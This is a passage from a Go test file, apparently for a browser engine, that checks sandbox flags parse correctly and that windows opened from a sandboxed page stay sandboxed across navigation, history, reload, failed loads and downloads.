			t.Errorf("%q: %q, %v, %v, back %v, want %q", tc.attr, text, err, err2, back, tc.want)
		}
	}
	s := Sandbox{sandboxEverything}
	if text, err := (Sandbox{}).MarshalText(); err != nil || len(text) > 0 || s.UnmarshalText(text) != nil || s != (Sandbox{}) {
		t.Errorf("none: %q, %v, back %v", text, err, s)
	}
	if err := s.UnmarshalText([]byte("allow-scripts")); err == nil {
		t.Error("allow-scripts alone is no sandbox")
	}
}

// TestSandboxedWindow: a window that a sandboxed document opened is
// sandboxed, whether it has a page of its own (SetSandbox) or shows in that
// of its opener (OpenHere).
func TestSandboxedWindow(t *testing.T) {
	const run = "<title>no</title><script>document.title = 'ran'</script>"
	s := &policySite{pages: map[string]string{
		"a.test/": "\n\n" + run, "b.test/pop": "\n\n" + run, "b.test/next": "\n\n" + run, "b.test/typed": "\n\n" + run,
		"b.test/f.zip": "Content-Type: application/zip\nContent-Disposition: attachment\n\nzip",
	}}
	saved := make(chan string, 4)
	p, _ := policyPage(t, s, Options{Download: func(_ context.Context, d Download) error { saved <- d.Name; return nil }}, "https://a.test/")
	failed := make(chan Sandbox, 4)
	p.Subscribe(func(e Event) {
		if f, ok := e.(NavigationFailedEvent); ok {
			failed <- f.Sandbox
		}
	})
	var box Sandbox
	if err := box.UnmarshalText([]byte("sandbox allow-popups")); err != nil {
		t.Fatal(err)
	}
	do := func(start func(func(string, error))) error {
		t.Helper()
		done := make(chan error, 1)
		start(func(_ string, err error) { done <- err })
		select {
		case err := <-done:
			return err
		case <-time.After(5 * time.Second):
			t.Fatal("no answer")
			return nil
		}
	}
	open := func(u string, sandbox Sandbox) error {
		t.Helper()
		return do(func(done func(string, error)) {
			p.OpenHere(WindowOpenEvent{URL: u, Origin: "https://a.test", Sandbox: sandbox}, done)
		})
	}
	typed := func(u string) error {
		t.Helper()
		return do(func(done func(string, error)) { p.StartNavigation(u, "", done) })
	}
	at := func(u, title string) {
		t.Helper()
		waitURL(t, p, u)
		expect(t, p, "document.title", title)
	}

	at("https://a.test/", "ran")
	if err := open("https://b.test/pop", box); err != nil {
		t.Fatal(err)
	}
	at("https://b.test/pop", "no")
	eval(t, p, "location = '/next'")
	at("https://b.test/next", "no")
	eval(t, p, "location = '#part'")
	at("https://b.test/next#part", "no")
	if err := do(p.Reload); err != nil {
		t.Error(err)
	}
	at("https://b.test/next#part", "no")
	p.GoHistory(-3)
	at("https://a.test/", "ran")
	p.GoHistory(3)
	at("https://b.test/next#part", "no")
	if err := typed("https://b.test/typed"); err != nil {
		t.Error(err)
	}
	at("https://b.test/typed", "ran")
	p.GoHistory(-1)
	at("https://b.test/next#part", "no")

	// the same address is another document in a sandbox
	if err := typed("https://a.test/"); err != nil {
		t.Error(err)
	}
	at("https://a.test/", "ran")
	if err := open("https://a.test/#here", box); err != nil {
		t.Error(err)
	}
	at("https://a.test/#here", "no")

	// a load that fails says what its error page needs to know
	if err := open("nosuch://b.test/", box); err == nil || <-failed != box {
		t.Error("a failed window lost its sandbox:", err)
	}
	if err := typed("nosuch://b.test/"); err == nil || <-failed != (Sandbox{}) {
		t.Error("what the user asked for is sandboxed:", err)
	}

	// a file is not saved, unless the sandbox allows it
	if err := open("https://b.test/f.zip", box); errors.Is(err, ErrDownload) || len(saved) > 0 {
		t.Error("downloaded in a sandbox:", err)
	}
	if err := box.UnmarshalText([]byte("sandbox allow-downloads")); err != nil {
		t.Fatal(err)
	}
	if err := open("https://b.test/f.zip", box); !errors.Is(err, ErrDownload) {
		t.Error("not downloaded:", err)
	}
	<-saved

	// a page of its own keeps the sandbox, whatever it shows
	p.SetSandbox(box)
	for _, u := range []string{"https://b.test/pop", "https://a.test/"} {
		if err := typed(u); err != nil {
			t.Error(err)
		}
		at(u, "no")
	}
}
